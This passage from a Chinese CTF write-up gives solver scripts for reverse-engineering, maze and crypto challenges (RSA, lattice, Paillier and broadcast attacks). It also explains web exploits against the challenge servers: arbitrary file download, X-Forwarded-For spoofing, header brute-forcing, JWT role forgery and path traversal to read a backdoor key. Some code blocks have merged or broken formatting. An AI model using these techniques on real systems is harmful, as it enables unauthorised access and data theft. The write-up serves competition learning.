        S[v8], S[v7] = S[v7], S[v8]

        keystream_index = (S[v7] + S[v8]) % 256
        keystream_byte = S[keystream_index]
        output_data[k] = keystream_byte ^ input_data[k]

    return bytes(output_data)

XTEA_DELTA_CONSTANT = 1640531527 # 0x61C88647

def calculate_encryption_v4_sequence(key_bytes):
    """计算加密轮次中 v4 值的序列。"""v4_sequence = [0]
    v4_current = 0
    k = [
        struct.unpack('<I', key_bytes[i*4 : i*4+4])[0]
        for i in range(4)
    ]

    for round_index in range(32):
        k2_index = round_index & 3
        k2 = k[k2_index]
        v4_update_term = (round_index ^ k2) - XTEA_DELTA_CONSTANT
        v4_current = (v4_current + v4_update_term) & 0xFFFFFFFF
        v4_sequence.append(v4_current)

    return v4_sequence

def decrypt_block_round(v6_end, v5_end, v4_start_of_round, v4_end_of_round, round_index, key_bytes):
    """解密定制 XTEA 变种的一轮。"""v6_end = v6_end & 0xFFFFFFFF
    v5_end = v5_end & 0xFFFFFFFF
    v4_start_of_round = v4_start_of_round & 0xFFFFFFFF
    v4_end_of_round = v4_end_of_round & 0xFFFFFFFF

    k = [
        struct.unpack('<I', key_bytes[i*4 : i*4+4])[0]
        for i in range(4)
    ]

    k3_index = (v4_end_of_round >> 11) & 3
    k3 = k[k3_index]
    intermediate_term2 = v6_end + ((v6_end >> 5) ^ (v6_end << 4))
    term2 = (k3 + v4_end_of_round) ^ intermediate_term2
    v5_start = (v5_end - term2) & 0xFFFFFFFF

    k1_index = v4_start_of_round & 3
    k1 = k[k1_index]
    intermediate_term1 = v5_start + ((v5_start >> 5) ^ (v5_start << 4))
    term1 = (k1 + v4_start_of_round) ^ intermediate_term1
    v6_start = (v6_end - term1) & 0xFFFFFFFF

    return (v6_start, v5_start)

def cbc_decrypt(ciphertext, key, iv):
    """使用定制 XTEA 变种以 CBC 模式解密密文。"""block_size = 8 # 字节
    if len(ciphertext) % block_size != 0:
        print(f"错误：密文长度 ({len(ciphertext)}) 不是分组大小 ({block_size}) 的倍数。无法执行 CBC 解密。")
        sys.exit(1)

    v4_sequence = calculate_encryption_v4_sequence(key)

    plaintext_bytes = bytearray()
    previous_ciphertext_block = iv

    for i in range(0, len(ciphertext), block_size):
        current_ciphertext_block = ciphertext[i : i + block_size]

        c0, c1 = struct.unpack('<II', current_ciphertext_block)

        decrypted_block_state = (c0, c1)

        for reverse_round_index in range(31, -1, -1):
             v4_start = v4_sequence[reverse_round_index]
             v4_end = v4_sequence[reverse_round_index + 1]

             decrypted_block_state = decrypt_block_round(
                 decrypted_block_state[0], decrypted_block_state[1],
                 v4_start, v4_end,
                 reverse_round_index,
                 key
             )

        p_prime_bytes = struct.pack('<II', decrypted_block_state[0], decrypted_block_state[1])

        plaintext_block = bytes([
            p_prime_bytes[j] ^ previous_ciphertext_block[j] for j in range(block_size)
        ])

        plaintext_bytes.extend(plaintext_block)

        previous_ciphertext_block = current_ciphertext_block

    return bytes(plaintext_bytes)
if not UNK_10170 or len(UNK_10170) != 16:
    print("错误：请提供 UNK_10170 的 16 字节数据，需从 SO 文件中提取。")
elif not UNK_10180 or len(UNK_10180) != 8:
     print("错误：请提供 UNK_10180 的 8 字节数据，需从 SO 文件中提取。")
elif not TARGET_CIPHERTEXT or len(TARGET_CIPHERTEXT) != 40: # <-- 检查长度为 40 字节
     print(f"错误：请提供 TARGET_CIPHERTEXT 的 **完整的 40 字节** 数据，需从 SO 文件中提取。")
     print(f"(当前提供的长度为 {len(TARGET_CIPHERTEXT)})")
else:
    print("占位符数据似乎已提供。尝试解密...")

    rc4_key_material = b"DoNotHackMe"
    S_box_for_73040 = rc4_ksa(rc4_key_material)
    KEY_QWORD_73040 = rc4_prga_sub_293E0(list(S_box_for_73040), UNK_10170)

    S_box_for_73050 = rc4_ksa(rc4_key_material)
    KEY_QWORD_73050 = rc4_prga_sub_293E0(list(S_box_for_73050), UNK_10180)

    print(f"派生出的加密密钥 (qword_73040): {KEY_QWORD_73040.hex()}")
    print(f"派生出的 IV (qword_73050): {KEY_QWORD_73050.hex()}")
    print(f"目标密文 (40字节): {TARGET_CIPHERTEXT.hex()}")

    decrypted_padded_plaintext = cbc_decrypt(TARGET_CIPHERTEXT, KEY_QWORD_73040, KEY_QWORD_73050)

    plaintext = decrypted_padded_plaintext.rstrip(b'\x00')

    print(f"\n解密后的填充明文 (40 字节): {decrypted_padded_plaintext.hex()}") # <-- 输出提示长度为 40

    try:
        flag = plaintext.decode('utf-8')
        print(f"恢复的 Flag (解码为 UTF-8): {flag}")
    except UnicodeDecodeError:
        print(f"无法将恢复的明文解码为 UTF-8。")
        print(f"恢复的明文字节 (十六进制): {plaintext.hex()}")
    except Exception as e:
        print(f"在最终处理过程中发生未知错误: {e}")

# palu{thiS_T1Me_it_seeM5_tO_8e_ReAl_te@}
```

### Game | Soap

迷宫，bfs求解最短路径

![](./images/65.webp)

但这道题明显多解，我最开始写的那个代码死活不对。。

然后叫ai给我出了一个全解代码（一开始是128个答案，但题目后面给的hint把范围缩小到64个了）

```python
import collections
import itertools
import hashlib

# Keep the original BFS to get distances, but modify it slightly or create a new one
# to just compute the distance grid efficiently.
def bfs_get_dist_grid(grid, start):
    """    使用 BFS 计算从 start 到所有可达点的最短距离，并返回距离网格。    """rows = len(grid)
    cols = len(grid[0])
    dist = [[float('inf') for _ in range(cols)] for _ in range(rows)] # 使用 inf 表示不可达或未访问

    queue = collections.deque([(start[0], start[1])]) # (row, col)
    dist[start[0]][start[1]] = 0

    dr = [-1, 1, 0, 0] # 方向：上, 下, 左, 右
    dc = [0, 0, -1, 1]

    # 可行走的字符集合 (保持与之前一致)
    walkable_chars = {'0', ' ', 'X', 'Y'}

    while queue:
        r, c = queue.popleft()

        for i in range(4):
            nr, nc = r + dr[i], c + dc[i]

            if 0 <= nr < rows and 0 <= nc < cols and grid[nr][nc] != '#' and dist[nr][nc] == float('inf'):
                dist[nr][nc] = dist[r][c] + 1
                queue.append((nr, nc))

    return dist # 返回完整的距离网格

def get_all_shortest_paths(grid, start, end, dist_grid):
    """    给定距离网格，递归回溯从 start 到 end 的所有最短路径。    """if dist_grid[end[0]][end[1]] == float('inf'):
        return [] # 如果终点不可达

    all_paths = []

    # 递归回溯函数
    def collect_paths(current_node, path_so_far):
        r, c = current_node

        if (r, c) == start:
            all_paths.append(list(reversed(path_so_far + [current_node]))) # 到达起点，添加完整路径 (反转)
            return

        # 探索邻居，只回溯到距离小 1 的邻居 (即在最短路径上)
        dr = [-1, 1, 0, 0]
        dc = [0, 0, -1, 1]

        for i in range(4):
            pr, pc = r + dr[i], c + dc[i] # Parent row/col

            # 检查边界
            if 0 <= pr < len(grid) and 0 <= pc < len(grid[0]):
                # 确保是从距离小 1 的点过来的
                if dist_grid[r][c] == dist_grid[pr][pc] + 1:
                     # 检查这个点不是障碍
                     if grid[pr][pc] != '#':
                        collect_paths((pr, pc), path_so_far + [current_node]) # 递归回溯

    # 从终点开始回溯
    collect_paths(end, [])

    return all_paths # 返回所有找到的最短路径坐标列表

def coords_to_wasd(path_coords_list):
    """    将坐标路径列表转换为 WASD 字符串。 (与之前相同)    """wasd_string = ""
    for i in range(len(path_coords_list) - 1):
        r1, c1 = path_coords_list[i]
        r2, c2 = path_coords_list[i+1]

        dr = r2 - r1
        dc = c2 - c1

        if dr == 1:
            wasd_string += 'S' # 向下
        elif dr == -1:
            wasd_string += 'W' # 向上
        elif dc == 1:
            wasd_string += 'D' # 向右
        elif dc == -1:
            wasd_string += 'A' # 向左

    return wasd_string

# 您提供的已经替换空格的迷宫地图字符串
maze_string_0_filled = """
##############################0#
#Y#0000000000000000000#0000000X
#0#0#############0###0#0###0##0#
#0#000#000000000#0#000#000#000##
#0#####0#######0###0#0###0###0##
#000#000#00000#0#000#000#0#000##
###0#0###0#####0#0#######0#0####
#0#000#0#00000#0#00000#000#000##
#0#####0#0###0#0#0###0#0#####0##
#000000000#000#0#000#0000000#0##
#0#########0#0#0#############0##
#000#0#00000#0#000#00000000000##
###0#0#0#########0#0#########0##
#0#0#0#00000000000#0#0000000#0##
#0#0#0#############0#0#####0#0##
#000#0000000#0000000#0#000#000##
0X0##0###0###0#0#####0#0########
#000#000#00000#000#0#0#000#000##
###0###0#########0#0#0#0#0#0#0##
#0#0#000#000#000#0#0#0#0#0#0#0##
#0#0###0#0#0#0#0#0#0#0###0#0#0##
#0#000#0#0#000#000#000#000#0#0##
#0###0###0###########0#0#0#0#0##
#000#000#00000000000#0#0#0#0#0##
#0#####0#0#########0#0#0###0#0##
#000#000#000#0000000#0#0#000#0##
###0#0#######0#######0#0#0###0##
#000#000#000#0#00000#0#000#000##
#0#####0#0#0#0#0#####0#####0#0##
#000000000#000#0000000000000#00#
0X0############0X0###########0X
#0##############0#############0#
"""

# --- 解析迷宫字符串到网格 ---
lines = maze_string_0_filled.strip().split('\n')
grid = []
expected_cols = 32

for i, line in enumerate(lines):
    if len(line) < expected_cols:
        processed_line = line.ljust(expected_cols, '0')
    elif len(line) > expected_cols:
         processed_line = line[:expected_cols]
    else:
        processed_line = line
    grid.append(list(processed_line))

rows = len(grid)
cols = len(grid[0]) if grid else 0
print(f"解析后的迷宫尺寸: {rows}x{cols}")

# 在网格中找到起始点 'Y' 和所有出口 'X' 的坐标
start_coord = None
exit_coords = []

for r in range(rows):
    for c in range(cols):
        if grid[r][c] == 'Y':
            start_coord = (r, c)
        elif grid[r][c] == 'X':
            exit_coords.append((r, c))

print(f"在地图中找到的起始点 Y: {start_coord}")
print(f"在地图中找到的出口点 X: {exit_coords} (共 {len(exit_coords)} 个)")

# 在继续之前，验证是否找到一个 Y 和 5 个 X
if start_coord is None:
    print("\n错误：未在地图中找到起始点 Y。")
elif len(exit_coords) != 5:
     print(f"\n错误：在地图中找到的出口数量不为 5 个，而是 {len(exit_coords)} 个。无法进行计算。")
else:
    print("\n成功在地图中找到所有关键点 (1个 Y, 5个 X)。正在计算关键点之间的最短路径距离...")

    # 预先计算所有关键点对之间的最短距离
    points = [start_coord] + exit_coords
    dist_data = {} # 存储 ((p1_r, p1_c), (p2_r, p2_c)): distance

    # 为了获取所有路径，我们需要从每个起点运行 BFS 来获取距离网格
    # 存储从每个关键点出发的距离网格
    dist_grids = {}
    for p in points:
         dist_grids[p] = bfs_get_dist_grid(grid, p)

    # 填充 dist_data 使用计算好的距离网格
    for i in range(len(points)):
        for j in range(i + 1, len(points)):
            p1 = points[i]
            p2 = points[j]
            # 从 p1 出发的距离网格中查找 p2 的距离
            dist = dist_grids[p1][p2[0]][p2[1]]
            if dist != float('inf'):
                 dist_data[(p1, p2)] = dist
                 dist_data[(p2, p1)] = dist # 距离是双向的

    # 找到访问所有出口的最短总路径 (从 Y 开始，遍历所有 X)
    min_total_dist = float('inf')
    optimal_permutations = [] # 存储所有达到最小距离的出口访问顺序

    print("\n正在查找访问所有出口的最短总距离...")

    for perm in itertools.permutations(exit_coords):
        current_total_dist = 0
        current_point = start_coord
        valid_permutation = True

        # 计算当前排列顺序的总距离
        for next_point in perm:
            pair = (current_point, next_point)
            if pair not in dist_data:
                 valid_permutation = False
                 break # 某段不可达

            current_total_dist += dist_data[pair]
            current_point = next_point

        if valid_permutation:
            if current_total_dist < min_total_dist:
                min_total_dist = current_total_dist
                optimal_permutations = [perm] # 找到更短的，清空并记录新的
            elif current_total_dist == min_total_dist:
                optimal_permutations.append(perm) # 找到同样短的，添加记录

    print(f"\n计算出的访问所有出口的最短总路径距离 (从 Y 开始): {min_total_dist} 步。")
    print(f"提示的最短路径距离: 290 步。")

    if min_total_dist == 290:
        print("计算结果与提示相符！正在生成所有最短路径的 WASD 序列...")

        all_shortest_wasd_paths = set() # 使用集合存储唯一的 WASD 序列 (大写)

        # 现在为每个达到最短总距离的排列组合生成所有可能的路径
        for opt_perm in optimal_permutations:
             segment_paths_lists = [] # 存储每个路径段的所有最短路径列表

             current_point = start_coord
             # 对于排列中的每个段 (Y -> X1, X1 -> X2, ...)
             for next_point in opt_perm:
                 # 从当前点的距离网格中获取该段的所有最短路径
                 segment_dist_grid = dist_grids[current_point]
                 # 调用新的函数获取所有路径
                 all_segment_paths = get_all_shortest_paths(grid, current_point, next_point, segment_dist_grid)
                 if not all_segment_paths:
                      segment_paths_lists = []
                      break
                 segment_paths_lists.append(all_segment_paths)
                 current_point = next_point

             if segment_paths_lists:
                 # 使用 itertools.product 组合所有路径段的所有可能组合
                 for path_combination in itertools.product(*segment_paths_lists):
                     combined_path_coords = []
                     for i, segment_path in enumerate(path_combination):
                         if i == 0:
                             combined_path_coords.extend(segment_path)
                         else:
                             combined_path_coords.extend(segment_path[1:])

                     wasd_path = coords_to_wasd(combined_path_coords) # 生成大写 WASD 路径
                     all_shortest_wasd_paths.add(wasd_path)

        # --- 筛选路径 (最后四步 SS DS), 转小写, 计算 MD5 ---
        filtered_md5s = []
        filter_suffix_uppercase = "SSDS" # 筛选条件 (大写)

        print(f"\n过滤路径：寻找最后四步为 '{filter_suffix_uppercase}' 的路径...")

        # 遍历所有找到的最短路径 (大写)
        for wasd_path_uppercase in all_shortest_wasd_paths:
            # 检查路径是否足够长且以指定的后缀结束
            if len(wasd_path_uppercase) >= len(filter_suffix_uppercase) and wasd_path_uppercase.endswith(filter_suffix_uppercase):
                # 将符合条件的路径转为小写
                wasd_path_lowercase = wasd_path_uppercase.lower()
                # 计算小写路径的 MD5 哈希值
                md5_hash = hashlib.md5(wasd_path_lowercase.encode('utf-8')).hexdigest()
                filtered_md5s.append(md5_hash)

        # 排序筛选后的哈希值以便输出顺序稳定
        sorted_filtered_md5s = sorted(filtered_md5s)

        print(f"\n共找到 {len(sorted_filtered_md5s)} 条长度为 {min_total_dist} 且最后四步为 '{filter_suffix_uppercase}' 的唯一最短路径。")
        print("这些路径（转为小写后）的 MD5 哈希值如下：")

        for i, md5_hash in enumerate(sorted_filtered_md5s):
            print(f"Filtered Path {i+1} MD5: {md5_hash}")

        print("\n对应的达到最短总距离的出口访问顺序 (从 Y 出发) 可能有:")
        point_names = {start_coord: 'Y'}
        for i, coord in enumerate(exit_coords):
             point_names[coord] = f'X{i+1}'

        for i, opt_perm in enumerate(optimal_permutations):
             path_points_sequence = [start_coord] + list(opt_perm)
             print(f"顺序 {i+1}: " + " -> ".join([f"{point_names.get(c, str(c))}{c}" for c in path_points_sequence]))

    else:
        print("计算结果与提示不符，请检查地图、坐标或算法实现。")
        print("\n未能找到访问所有出口的有效路径或最短距离不为290。")
```

爆出来的答案一个个试，试到第41个对了

![](./images/66.webp)

palu{990fd7773f450f1f13bf08a367fe95ea}

## Crypto

### 循环锁链 | Sean

还好最后出了，不然我要骂人了，虽然挺好想，但是要是一下没对上脑电波绕进去了，那就挺难受了

原理不用细说，看代码就懂了

```python
cipher = open("flag.enc", "rb").read()

for index in range(len(cipher)):
    flag = []
    for i in range(len(cipher)):
        key = ord("p")^cipher[index]
        if i == 0:
            ch = cipher[index+0] ^ key
        else:
            ch = cipher[(index+i)%len(cipher)] ^ flag[-1]
        flag.append(ch)

    print(f'{index:4} {"".join([chr(i) for i in flag])}')
```

### RSA_Quartic_Quandary | Sean

签到题，不用说

```python
from Crypto.Util.number import long_to_bytes

n = 125997816345753096048865891139073286898143461169514858050232837657906289840897974068391106608902082960171083817785532702158298589600947834699494234633846206712414663927142998976208173208829799860130354978308649020815886262453865196867390105038666506017720712272359417586671917060323891124382072599746305448903
e = 65537
c = 16076213508704830809521504161524867240789661063230251272973700316524961511842110066547743812160813341691286895800830395413052502516451815705610447484880112548934311914559776633140762863945819054432492392315491109745915225117227073045171062365772401296382778452901831550773993089344837645958797206220200272941
s = 35935569267272146368441512592153486419244649035623643902985220815940198358146024590300394059909370115858091217597774010493938674472746828352595432824315405933241792789402041405932624651226442192749572918686958461029988244396875361295785103356745756304497466567342796329331150560777052588294638069488836419744297241409127729615544668547101580333420563318486256358906310909703237944327684178950282413703357020770127158209107658407007489563388980582632159120621869165333921661377997970334407786581024278698231418756106787058054355713472306409772260619117725561889350862414726861327985706773512963177174611689685575805282

tmp = s + 2*n**2
tmp = tmp.nth_root(2)
tmp += 2*n
tmp = tmp.nth_root(2)

R.<x> = PolynomialRing(ZZ)
f = tmp*x-x^2-n
res = f.roots()
p = res[0][0]
print(p)
assert n%p == 0
q = n//p
d = pow(e, -1, (p-1)*(q-1))
m = pow(c, d, n)
print(long_to_bytes(int(m)))

# palu{This_is_a_fake_flag_change_it_for_real_use}
```

### 易如反掌 | Sean

（唉唉，确实易如反掌，很签到，只不过我忘了绝对值了，有点被硬控。

其实看到题目大概就能想到是类似维纳攻击那种，但是维纳攻击只有一对n和e，而这里给出了4对。其实如果知道的话就很容易想到，维纳攻击的格攻击方法，然后很容易把四对n和e放到一个格里面

还要注意一点是，这里的phi不是欧拉函数，但是吧原理上大差不差

```python
import hashlib

Ns = [23796646026878116589547283793150995927866567938335548416869023482791889761195291718895745055959853934513618760888513821480917766191633897946306199721200583177442944168533218236080466338723721813833112934172813408785753690869328477108925253250272864647989241887047368829689684698870160049332949549671046125158024445929082758264311584669347802324514633164611600348485747482925940752960745308927584754759033237553398957651216385369140164712159020014009858771182426893515016507774993840721603911101735647966838456333878426803669855790758035721418868768618171692143354466457771363078719423863861881209003100274869680348729, 19552522218179875003847447592795537408210008360038264050591506858077823059915495579150792312404199675077331435544143983146080988327453540449160493126531689234464110427289951139790715136775261122038034076109559997394039408007831367922647325571759843192843854522333120187643778356206039403073606561618190519937691323868253954852564110558105862497499849080112804340364976236598384571278659796189204447521325485338769935361453819608921520780103184296098278610439625935404967972315908808657494638735904210709873823527111315139018387713381604550946445856087746716671838144925662314348628830687634437271225081272705532826343, 20588310030910623387356293638800302031856407530120841616298227518984893505166480372963166394317326422544430837759332223527939420321960057410073228508230111170414845403161052128790464277007579491219950440477721075788978767309211469555824310913593208232853272958011299985202799390532181335087622499894389777412111445377637396650710486263652440053717323053536700098339137819966260269752816515681602936416736576044630343136577023173210517247609888936337876211461528203642347119434700140264859102502126842250671976238033270367185358966766106988830596616311824691409766437473419074865115209866730272194297815209976737570183, 18468380817178794606027384089796802449939260582378979728469492439450780893746976934315768186829245395964644992296264093276556001477514083927556578752836255491334765496791841945178275793885002188397918857222419803612711637177559554489679414049308077300718317502586411333302434329130562745942681716547306138457088216901181646333860559988117376012816579422902808478175975263110581667936249474308868051767856694498210084853797453949193117835061402537058150493808371384063278793041752943930928932275052745657700368980150842377283198946138726219378646040515809994704174471793592322237777371900834531014326150160506449286179]
Es = [229904181453273080302209653709086531153804577507365859149808244958841045687064628362978517491609413507875726243121473678430010600891588643092042173698830147997497783886459583186019270582236955524620567373560535686287255124958954671737097645556109314142383275516997850786599322033792080045303427363366927030304214333894247469120513426641296678531965795930756543043851154646310114366477311633838078242963665452936523438928643273392454483600446242320078010627755587492056369779661382734170244060951095344418599686788550312205964136120979823565225768814898285224838691541122088693411388097496320157113230752327025862802020421665288007529320920942060329299409362236414929126050037144149017275031336018100081931062647888329912802477032857776085190828105602067426203163344931483638271679183910241511044338001446584634203146294743522375846913845041274967653508735863706778364499099286484552570083394223973734909997825522191349543295855925973354640349809770822075226834555111927586299176453943116511915434890643239957459427390624136283086434711471863737451011157026905191204496081860277138227247744470804087252965368757930797560277881668806206419629425126031049566579233056222579590529869798537893505779097868221221068867624660759084762471141, 374749619911728044650812367560174497001343067563440477135516664935394734686391543012901514676044211541958613458868769659861216149364768233000844624035620893309356372294598009760824255187442531508754966566917198975934706398309982525100772311586501118200858124845012643495006029930202324305874402291277845166060497038915773767003006049720519011634861166208163030159519901867416488082395270295488885724507937683469910251316231210838654273986152493722244271430422693265608430755620420680629979226285393465423870727975987787149515374769359243334743541460110042872587610309611770320600248289328406805995688596910226273861759369388105641549933915686192055533242723330981192183310876306968103333706140401422550917946410378174896274789619184565321544130428008804628699594759946577979319393247067750024729672029363433673084437510430506410293512293930056667971242862448029841846596288648691077795207341975907335202945548990662460491169957175452745622341245617265849042542964819126377775749222973138584978725470886059043251544634105653274564085280013340679259157119014619894553239015777411757887293044706448625760604242512494466386343040583010961386979963779928616733980046763291988848903515836247301007113187121999960487508948748354549628160741, 111738429639840672983162926852338651562094139707285850255632987705635459657893186493838711733560515475806567653354737245246745810892238414756414117557971683747269900627524702653772058841085258035513296218047505149691384287812041721130367506731427022265277885965948486359682023555050085264531256406043361391744086539522028829421284667293339869140564699750714145488199268791908205712660933607330454849730499840287271163350865799682565216636393526339218836244889719975150503253630419647851422620890082315396457329065508602521784001607236788620811397449483104884860551374031790663030220424841642241965983726516537123807061999084476076850833658360594525986997125319941689903869138176347916707622148840226672408554102717625456819726220575710494929111642866840516339713870850732638906870325693572445316904688582043485093120585767903009745325497085286577015692005747499504730575062998090846463157669448943725039951120963375521054164657547731579771203443617489609201617736584055562887243883898406182052632245189418568410854530995044542628531851356363297989653392057214167031332353949367816700838296651167799441279086074308299608106786918676697564002641234952760724731325383088682051108589283162705846714876543662335188222683115878319143239781, 185935167438248768027713217055147583431480103445262049361952417166499278728434926508937684304985810617277398880507451351333771783039360671467147075085417403764439214700549777320094501151755362122677245586884124615115132430034242191429064710012407308619977881929109092467325180864745257810774684549914888829203014922855369708286801194645263982661023515570231007900615244109762444081806466412714045462184361892356485713147687194230341085490571821445962465385514845915484336766973332384198790601633964078447446832581798146300515184339036127604597014458389481920870330726947546808739829589808006774479656385317205167932706748974482578749055876192429032258189528408353619365693624106394913101463023497175917598944803733849984703912670992613579847331081015979121834040110652608301633876167262248103403520536210279949844194696898862249482809107840303473964914083996538912970715834110371196970613332286296427286356036576876121010776933023901744994067564045429384172315640135483480089769992730928266885675143187679290648773060781987273082229827156531141515679114580622348238382074084270808291251400949744720804368426414308355267344210055608246286737478682527960260877955900464059404976906697164610891962198768354924180929300959036213841843941]

ge = [[0]*5 for _ in range(5)]
for i in range(4):
    ge[i][i] = Ns[i]**2
    ge[-1][i] = Es[i]

K = Ns[0]

ge[-1][-1] = K

Ge = Matrix(ZZ, ge)
L = Ge.LLL()

if L[0,-1] % K == 0:
    d = abs(L[0,-1] // K)
    flag = "palu{" + hashlib.md5(str(d).encode()).hexdigest() + "}"
    print(int(d).bit_length())
    print(d.is_prime())
    print(flag)

# palu{b1fc01a38bae760451bcffe777e51b1d}
```

### 欧几里得 | Pure

Paillier密码系统的加法同态性质

已知是palu开头

EXP：

```python
from Crypto.Util.number import long_to_bytes

c = 1426774899479339414711783875769670405758108494041927642533743607154735397076811133205075799614352194241060726689487117802867974494099614371033282640015883625484033889861

# 计算S的值
r = 65536  # 256^2
n = 35
S = (pow(r, n) - 1) // (r - 1)

# 枚举所有可能的k值（两字节，0到65535）for k in range(0, 65536):
    m2 = k * S
    m1 = c - m2
    # 将m1转换为字节
    bytes_val = long_to_bytes(m1)
    # 检查是否以b'palu'开头if bytes_val.startswith(b'palu'):
        print(f"Found k = {k}")
        print("Flag:", bytes_val.decode())
        break

        #palu{48b635a7a2474ef743e333478b67a2f5}
```

### 星际广播站 | Pure & Sean

```python
const loginForm = document.querySelector('form[action="/login"]');
if (loginForm) {
    loginForm.addEventListener('submit', asyncfunction(event) {
        event.preventDefault();
        const passwordInput = document.getElementById('password');
        const password = passwordInput.value;

        const hiddenPasswordInput = document.createElement('input');
        hiddenPasswordInput.type= 'hidden';
        hiddenPasswordInput.name= 'password_hash';
        hiddenPasswordInput.value= password;
        loginForm.appendChild(hiddenPasswordInput);

        passwordInput.removeAttribute('name');

        loginForm.submit();
    });
}

functiondownloadAppFile(filename) {
    const iframe = document.createElement('iframe');
    iframe.style.display= 'none';
    document.body.appendChild(iframe);
    const downloadUrl = `/file/download?path=${encodeURIComponent(filename)}`;
    iframe.src= downloadUrl;

    setTimeout(() => {
        document.body.removeChild(iframe);
    }, 2000);
}
```

先看前端源码，发现除了验证登录之外还可以进行文件下载，那我们直接控制台调用downloadAppFile(‘app.py’);(因为是由python写的所以猜测app.py)，成功得到源码

源码中有一段很有意思：

```python
# 修改数据库路径
# Ensure this line points to the data directory
DATABASE = 'data/users.db'
E = getPrime(7)
NUM_USERS = 128
```

把数据库路径给了，而且看

```python
username = request.form['username']
password_hash_attempt = sm3_hash(request.form['password_hash'])
```

感觉密码是要和数据库那边验证的一样，所以尝试下载数据库，同样是调用downloadAppFile(‘data/users.db’);，下载成功

得到了网页源码和数据库，数据库中存了每个账号对应的n

翻看源码能发现密码是用用户名作为随机数种子生成的随机密码，找到POST两个参数名username和password_hash。有128个用户，所以用脚本批量获取用户对应的c（这里发现c是由span元素包裹的data-value类下，于是就直接查找这个类读取c），然后再从数据库中读取n。

用广播攻击，解出m

```python
import random
import requests
import string
import sqlite3
from bs4 import BeautifulSoup
from Crypto.Util.number import *
import gmpy2

PORT = XXXX
ADDR = f"http://challenge.qsnctf.com:{}"

conn = sqlite3.connect('users.db')
cursor = conn.cursor()

ns = []
cs = []

for username in range(1,128+1):
    cursor.execute("SELECT n FROM users WHERE username = ?", (username,))
    result = cursor.fetchone()
    assert result is not None
    ns += [int(result[0])]

def get_c(username):
    global cs
    random.seed(str(username))
    password = "".join(random.choices(string.ascii_letters + string.digits, k=6))

    response = requests.post(ADDR + "/login", data={"username": username, "password_hash": password})
    # print(response.text)
    soup = BeautifulSoup(response.text, 'html.parser')
    c = soup.find('span', class_='data-value')
    cs += [int(c.text)]

for i in range(1, 128+1):
    get_c(i)

N = 1

for n in ns:
    N*=n
M_list=[]
for n in ns:
    M_list.append(N//n)
t_list=[]
i=1
for i in range (len(ns)):
    t_list.append(pow(M_list[i],-1,ns[i]))
summary = 0
for i in range(len(ns)):
    summary=(summary+cs[i]*t_list[i]*M_list[i])%N
m = gmpy2.iroot(summary,127)[0]

print(long_to_bytes(m))

# palu{1f7f57ad216340b1a99f48359dcac478}
```

### 轮回密码 | Sean

最后应该是看一直没人做出来，把key放出来了，那么就很简单了

```python
import base64

def samsara_decrypt(cipher, key_word):
    phase1 = bytes([cipher[i] ^ key_word[i % len(key_word)] for i in range(len(cipher))])

    cycle_step = len(key_word) % 6 + 1

    phase2 = bytes([(c >> (8 - cycle_step)) | ((c << cycle_step) & 0xFF) for c in phase1])

    phase3 = base64.b85decode(phase2)

    return bytes([(c >> (8 - cycle_step)) | ((c << cycle_step) & 0xFF) for c in phase3])

if __name__ == "__main__":
    c = "y¦_6>X¬y!,!n¡mSaÜñüë9¼6".encode("latin-1")
    key = b"Bore"
    plain = samsara_decrypt(c, key)
    print(plain)
```

## Web

### CatBank | Pure

注册2-3个账号，发现能转钱到负数，就直接转给另一个号一百万即可

![](./images/67.webp)

当时好像要刚好才行，之前超了几分钱就没回显

![](./images/68.webp)

### CatNet | Pure

先扫目录:

![](./images/69.webp)

尝试访问，发现需要本地IP才可以进入，那么直接抓包XFF：

![](./images/70.webp)

然后看到：

```
function getFlag() {
    fetch('/admin/flag', {
        headers: {
            'X-Internal-Auth': 'cateye-internal-000'
            }
        }
```

就直接在添加一条X-Internal-Auth: cateye-internal-xxx

然后爆破这个三位数即可

![](./images/71.webp)

### 猫猫的秘密 | Pure

```javascript

        document.getElementById('getSecretBtn').addEventListener('click', async () => {
            try {
                const response = await fetch('/get_secret', {
                    method: 'GET',
                    headers: {
                        'Authorization': token
                    }
                });

                const data = await response.json();

                if (response.ok) {
                    let resultText = `${data.message}\n\n`;

                    if (data.public) {
                        resultText += `${data.public}\n\n`;
                    }

                    if (data.confidential) {
                        resultText += `猫猫信息: ${data.confidential}\n\n`;
                    }

                    if (data.flag) {
                        resultText += `Flag: ${data.flag}`;
                    }

                    document.getElementById('secretResult').textContent = resultText;
                } else {
                    document.getElementById('secretResult').textContent = `错误: ${data.error}`;
                }

                document.getElementById('secretResult').classList.remove('hidden');
            } catch (error) {
                document.getElementById('secretResult').textContent = `发生错误: ${error.message}`;
                document.getElementById('secretResult').classList.remove('hidden');
            }
        });

        document.getElementById('logoutBtn').addEventListener('click', () => {
            token = '';
            document.getElementById('username').value = '';
            document.getElementById('password').value = '';
            document.getElementById('loginResult').classList.add('hidden');
            document.getElementById('secretResult').classList.add('hidden');
            document.getElementById('secretSection').classList.add('hidden');
            document.getElementById('loginSection').classList.remove('hidden');
        });

```

看到前端源码，应该是要个token然后访问/get_secret，然后认证通过了就可以

然后看到是要添加一个Authorization，然后后面跟token

反正只会JWT，拦截的时候又没给cookie，就尝试构造JWT

![](./images/72.webp)

喵喵喵?，你想看什么捏。发现有回显，那看来就是JWT了，但是看下面这几段：

```
document.getElementById('loginResult').classList.add('hidden');
document.getElementById('secretResult').classList.add('hidden');
document.getElementById('secretSection').classList.add('hidden');
document.getElementById('loginSection').classList.remove('hidden');
```

总感觉还缺一段验证，想到可能是要admin验证，一开始尝试换username没有成功，就尝试加了个role

，然后就结束了…..

![](./images/73.webp)

palu{0b503f28af6f4d7987e832174284cb40}

### Ezblog | Pure

首先下载源码，看到：

```
@Mapping("/backdoor")
   publicStringbackdoor(@Param("key") String key) {
      if ("********".equals(key)) {
         Stringflag=System.getenv("FLAG");
         return "flag is " + flag;
      } else {
         return "you are god";
      }
   }
```

有个后门，要求backdoor?key=，里面需要符合给的值就可以得出flag，但这里没给，接着看

```
@SolonMainpublicclass App {
   publicstaticvoidmain(String[] args) {
      Solon.start(App.class, args, (app) -> {
         StaticMappings.add("/assets/", newFileStaticRepository("/app/assets"));
      });
   }
}
```

这里给了个静态的目录，结合题目所给的/app，可以尝试访问assets/../app.jar，但是发现我的浏览器都访问不了，但是Bp里面有反应，但是是乱码，然后导出到内嵌浏览器查看：

![](./images/74.webp)

又是源码，打开发现key值出现，直接访问即可

![](./images/75.webp)

palu{91ffcbb02e904b699cf3639af74ad2af}
